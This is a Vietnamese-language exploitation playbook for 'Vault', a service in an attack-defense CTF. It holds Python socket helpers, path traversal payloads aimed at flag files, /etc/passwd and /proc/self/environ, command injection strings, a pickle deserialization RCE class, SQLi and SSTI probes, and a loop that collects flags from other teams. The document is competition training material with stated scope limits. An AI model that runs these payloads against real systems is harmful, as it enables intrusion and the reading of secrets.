# Vault (61551) — Hướng dẫn viết script khai thác

> **Phạm vi và nguyên tắc:** chỉ dùng trong A-D với Vault của đội khác; chỉ đọc flag, không sửa/xoá dữ liệu, không restart/crash service, không DoS/flood. Test payload trên môi trường local trước khi gửi tới đội khác. Không dùng AI/LLM trong giờ thi. Vault **có flag tấn công** và là node **Actions on Objectives** — ưu tiên path traversal/đọc file (flag), command injection, deserialization; khi có exploit ổn định, chạy đầu tiên mỗi tick.

---

## 1. Mục tiêu khai thác Vault

- Nhận dạng giao thức TCP dòng lệnh, banner, prompt, bảng lệnh (`HELP`).
- Tìm lỗi theo thứ tự ưu tiên: path traversal/arbitrary file read → command injection → deserialization RCE → auth bypass → logic đối soát → SQLi/injection khác → buffer overflow (nếu binary C).
- Lấy flag `W1{...}` của tick hiện tại từ mỗi đối thủ, gom vào file và nộp ngay trước khi hết tick.

---

## 2. Bộ khung giao tiếp TCP

```python
import re
import socket
import time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")


def recv_for(sock: socket.socket, wait: float = 0.8, max_bytes: int = 65536) -> bytes:
    sock.settimeout(wait)
    out = b""
    while len(out) < max_bytes:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        except OSError:
            break
        if not chunk:
            break
        out += chunk
    return out


def tcp_session(host: str, port: int, lines: list[str],
                wait: float = 0.8, timeout: float = 5.0) -> tuple[str, str]:
    with socket.create_connection((host, port), timeout=timeout) as s:
        banner = recv_for(s, 0.5)
        outputs = []
        for line in lines:
            s.sendall((line + "\n").encode())
            time.sleep(0.05)
            outputs.append(recv_for(s, wait))
    return banner.decode("utf-8", "replace"), b"".join(outputs).decode("utf-8", "replace")


def extract_flag(text: str) -> str | None:
    m = FLAG_RE.search(text)
    return m.group(0) if m else None
```

---

## 3. Trinh sát giao thức và bảng lệnh

```python
def recon(host: str, port: int = 61551):
    banner, out = tcp_session(host, port, ["HELP", "LIST", "?", ""])
    print("BANNER:", banner)
    print("RESP:", out[:2000])

    _, err = tcp_session(host, port, ["NO_SUCH_COMMAND_123"])
    print("ERROR:", err[:1000])
```

- Ghi lại banner/prompt, danh sách lệnh, cú pháp, thông báo lỗi (thường lộ đường dẫn file, tên field, stack trace).
- Thử các lệnh phổ biến nếu `HELP` thiếu: `LIST`, `GET`, `READ`, `LOAD`, `RECON`, `VERIFY`, `SEARCH`, `STATUS`, `VERSION`, `WHOAMI`, `EXPORT`, `STORE`, `AUTH`.
- Thử lệnh nhạy cảm trước khi xác thực (nếu có auth) để kiểm tra thiếu auth.

---

## 4. Path traversal / arbitrary file read (ưu tiên số 1)

### 4.1. Bộ payload thử

```python
TRAVERSAL_PAYLOADS = [
    "../flag.txt",
    "../../flag.txt",
    "../../../flag.txt",
    "../../../../flag.txt",
    "../../../../etc/passwd",
    "....//flag.txt",
    "..%2fflag.txt",
    "..%252fflag.txt",
    "..././flag.txt",
    "/etc/passwd",
    "/flag.txt",
    "/app/flag.txt",
    "/proc/self/environ",
]
```

### 4.2. Script gửi payload qua lệnh đọc/tra cứu

```python
def probe_read(host: str, port: int, command: str, payloads: list[str],
               wait: float = 0.8, timeout: float = 5.0):
    hits = []
    for p in payloads:
        line = f"{command} {p}"
        try:
            _, out = tcp_session(host, port, [line], wait=wait, timeout=timeout)
        except OSError as e:
            print("[!] lỗi kết nối:", e)
            continue
        flag = extract_flag(out)
        print(f"{line[:60]!r} -> {out[:220]!r}")
        if flag:
            hits.append((line, flag))
        time.sleep(0.08)
    return hits
```

- `command` có thể là `GET`, `READ`, `LOAD`, `FILE`, `SHOW`, `RECON`… tùy source thực tế.
- Đường dẫn flag thật lấy từ source/tài liệu/compose (ví dụ thư mục làm việc, `/flag`, `/app/flag`…); tránh đoán mò quá nhiều.
- Chỉ đọc file cần thiết; không đọc/ghi file hệ thống ngoài phạm vi; không gửi payload phá hoại.

---

## 5. Command injection

### 5.1. Payload thử

```python
INJECTION_PAYLOADS = [
    "; id",
    "| id",
    "&& id",
    "$(id)",
    "`id`",
    "x; echo MARK",
    "x$(echo MARK)",
    "x`echo MARK`",
    "x\nid",
]
```

### 5.2. Script kiểm tra

```python
def probe_injection(host: str, port: int, command: str, payloads: list[str]):
    hits = []
    for p in payloads:
        line = f"{command} {p}"
        try:
            _, out = tcp_session(host, port, [line], wait=0.9)
        except OSError as e:
            print("[!] lỗi kết nối:", e)
            continue
        hit = ("MARK" in out) or ("uid=" in out) or bool(FLAG_RE.search(out))
        print(f"{line[:60]!r} -> hit={hit} {out[:200]!r}")
        if hit:
            hits.append((line, out))
        time.sleep(0.08)
    return hits
```

- Khi biết đường dẫn flag từ source, thay `id` bằng lệnh đọc file ví dụ `cat <path>` để lấy flag trong output.
- Blind injection: `; sleep 2` chỉ trên local trước; tránh gửi nhiều lần lên remote.

---

## 6. Deserialization RCE (nếu source dùng pickle/yaml trên dữ liệu mạng)

```python
import base64
import pickle
import subprocess

# Đường dẫn flag lấy từ source/tài liệu; đây là payload minh hoạ đọc file.
FLAG_PATH = "flag.txt"

class PickleRCE:
    def __reduce__(self):
        return (subprocess.check_output, (["cat", FLAG_PATH],))

payload_b64 = base64.b64encode(pickle.dumps(PickleRCE())).decode()
```

Gửi qua đúng lệnh/field mà source chỉ ra (ví dụ `IMPORT <b64>`, `LOAD <b64>`, body base64…), đọc phản hồi và regex `W1{...}`. Với YAML không an toàn, dùng payload `!!python/object/apply:...` phù hợp thư viện; không gửi payload phá hoại/ghi file.

---

## 7. Auth bypass, logic đối soát và các lỗi khác

### 7.1. Kiểm tra thiếu auth/xác thực yếu

```python
def probe_auth(host: str, port: int, commands: list[str], tokens: list[str]):
    for cmd in commands:
        _, out = tcp_session(host, port, [cmd])
        print(f"pre-auth {cmd!r} -> {out[:200]!r}")

    for tok in tokens:
        _, out = tcp_session(host, port, ["AUTH " + tok, commands[0] if commands else "LIST"])
        print(f"token={tok!r} -> {out[:200]!r}")
```

- Thử gọi lệnh nhạy cảm trước khi auth; token rỗng; tài khoản mặc định nếu có login (`admin/admin`, `guest/guest`).
- Quan sát khác biệt thông báo lỗi để suy luận logic xác thực.

### 7.2. Logic đối soát

- Thử gửi record giả theo `order/ref/lot/stage` với field thiếu/sai kiểu/trùng lặp để xem phản hồi.
- Kiểm tra lệnh `RECON/VERIFY/SEARCH` xem có trả dữ liệu ngoài phạm vi hoặc lộ flag khi điều kiện đúng không.
- Đọc source để biết điều kiện chính xác; không spam thử vô hạn.

### 7.3. SQLi / SSTI / format string

- SQLi: thử `'`, `"`, `' OR 1=1--`, `' UNION SELECT ...` ở lệnh tìm kiếm/lọc nếu service dùng DB.
- SSTI: `{{7*7}}`, `${7*7}`; nếu trả `49`, đọc source chọn payload phù hợp.
- Binary C: kiểm tra `strcpy/gets/sprintf`, thử chuỗi dài/format string trên local trước (tham khảo mục 8).

---

## 8. Binary exploitation (nếu Vault là binary C/C++)

```bash
file vault
checksec --file=vault
strings -n 6 vault | head -100
objdump -d -M intel vault | less
```

- Tìm hàm đọc flag/so sánh/`system`/`execve` bằng Ghidra/objdump; tìm offset buffer overflow bằng cyclic trên local; viết script pwntools tương tự Ember/Depot.
- Không gửi payload gây crash tới đội khác; nếu binary khó, quay lại các lỗi đọc file/command injection/deserialization.

---

## 9. Script chạy tự động nhiều đội (mẫu)

```python
#!/usr/bin/env python3
"""Khung chạy exploit Vault cho nhiều đội — chỉ đọc flag, giới hạn tần suất."""
import re, socket, time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")
TARGETS = [f"10.60.{i}.10" for i in range(1, 8)]
SELF_IP = "10.60.X.10"   # đổi thành IP đội mình
PORT = 61551

def recv_for(s, wait=0.8):
    s.settimeout(wait)
    out = b""
    while True:
        try:
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        out += d
    return out

def exploit_one(host: str) -> set[str]:
    flags = set()
    try:
        with socket.create_connection((host, PORT), timeout=4) as s:
            s.settimeout(0.5)
            try:
                s.recv(4096)
            except socket.timeout:
                pass
            # Thay bằng lệnh/payload đã kiểm chứng từ source thật:
            lines = ["HELP", "LIST"]
            for line in lines:
                s.sendall((line + "\n").encode())
                time.sleep(0.1)
                data = recv_for(s, 0.8).decode("utf-8", "replace")
                flags.update(FLAG_RE.findall(data))
    except OSError as e:
        print(f"[!] {host}: {e}")
    return flags

if __name__ == "__main__":
    all_flags = set()
    for host in TARGETS:
        if host == SELF_IP:
            continue
        got = exploit_one(host)
        print(host, sorted(got))
        all_flags.update(got)
        time.sleep(0.2)
    with open("flags_vault.txt", "w", encoding="utf-8") as f:
        for fl in sorted(all_flags):
            f.write(fl + "\n")
    print("Tổng flag:", len(all_flags))
```

Sau khi có file flag:

```bash
python3 scripts/submit_flags.py --file flags_vault.txt
```

---

## 10. Trình tự thao tác và ghi chú

1. Đọc source/tài liệu Vault thật: bảng lệnh, parser, chỗ đọc file, auth, logic đối soát, vị trí flag.
2. Kết nối local/đội mình để xem banner, `HELP`, phản hồi lỗi.
3. Thử lần lượt: path traversal/đọc file → command injection → deserialization → auth bypass → logic đối soát → SQLi/binary.
4. Khi có payload đọc flag, kiểm tra local trước, rồi chạy cho 6 đối thủ; gom flag duy nhất vào file theo round.
5. Nộp ngay trước khi hết tick bằng `scripts/submit_flags.py`; nếu Vault khó quá vẫn tận dụng Ember + Depot để có điểm đều mỗi round.
6. Không gửi payload làm crash/treo service đối thủ; không sửa/xoá dữ liệu; không chia sẻ flag/exploit ra ngoài đội.
